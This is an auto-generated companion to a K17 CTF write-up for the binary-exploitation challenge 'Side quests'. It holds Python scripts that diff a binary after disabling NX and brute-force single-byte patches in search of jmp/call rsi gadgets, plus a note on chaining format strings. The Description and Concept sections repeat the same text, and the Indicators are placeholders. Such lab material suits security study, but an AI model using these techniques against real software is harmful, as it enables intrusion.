# Side quests

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6AB78390901ABE80`
> Repository: unswsecsoc/2025-k17-ctf
> Original path: binary/holes/writeup.md
> Source: https://github.com/unswsecsoc/2025-k17-ctf/blob/87a8b7fa3a11676233f64ab30f1a040f182fcebc/binary/holes/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** 2025 K 17 CTF
**Difficulty:** 

## Description

We can now modify a byte to try and call our input which is fgets'd in. A key idea is the plt table, which call GOT addresses via pointer reference! We can write our own assembly and try and play around with combinations that will give us jmp rsi or call rsi (recall this is where our input is stored before calling printf). Demonstration of this:

## Concept

We can now modify a byte to try and call our input which is fgets'd in. A key idea is the plt table, which call GOT addresses via pointer reference! We can write our own assembly and try and play around with combinations that will give us jmp rsi or call rsi (recall this is where our input is stored before calling printf). Demonstration of this:

## Objective

Reproduce the documented solution for Side quests and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

pwntools, gdb, strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```py
from pwn import *
from shutil import copy, move

copy("binary", "old_binary")

p = ELF("./binary")

# for some reason this is in place lmao
p.disable_nx()

move("binary", "new_binary")
move("old_binary", "binary")

f1 = open("binary", "rb").read()
f2 = open("new_binary", "rb").read()

for i, byte_pair in enumerate(zip(f1, f2)):
    if byte_pair[0] != byte_pair[1]:
        print(hex(i), byte_pair)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
More complicated solution for holes: 
call fflush -> call _start 
lea rdi, [rel data_402017]  {"Hello %s"} -> xchg rdi, rax
this will give you infinite format strings

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```py
from subprocess import check_output
from time import time

candidates = [b"jmp   rsi", b"call   rsi", b"jmp   [rsi]", b"call   [rsi]",
              b"jmp   r9", b"call   r9", b"jmp   [r9]", b"call   [r9]"]

start = time()
for i in range(0x11c9, 0x1202):
    for new_byte in range(256):
        with open("binary", "rb") as f:
            with open("new_binary", "wb") as g:
                new_bytes = list(f.read())
                new_bytes[i] = new_byte
                g.write(bytes(new_bytes))
        output = check_output("""bash -c 'echo "disas main" | gdb new_binary'""", shell=True)
        for candidate in candidates:
            if candidate in output:
                print(i, new_byte, "FOUND")

    print("Checking new byte")

print(time() - start, "seconds")
```

## Source

- Repository: `unswsecsoc/2025-k17-ctf`
- Path: `binary/holes/writeup.md`
- Commit: `87a8b7fa3a11676233f64ab30f1a040f182fcebc`
- URL: https://github.com/unswsecsoc/2025-k17-ctf/blob/87a8b7fa3a11676233f64ab30f1a040f182fcebc/binary/holes/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
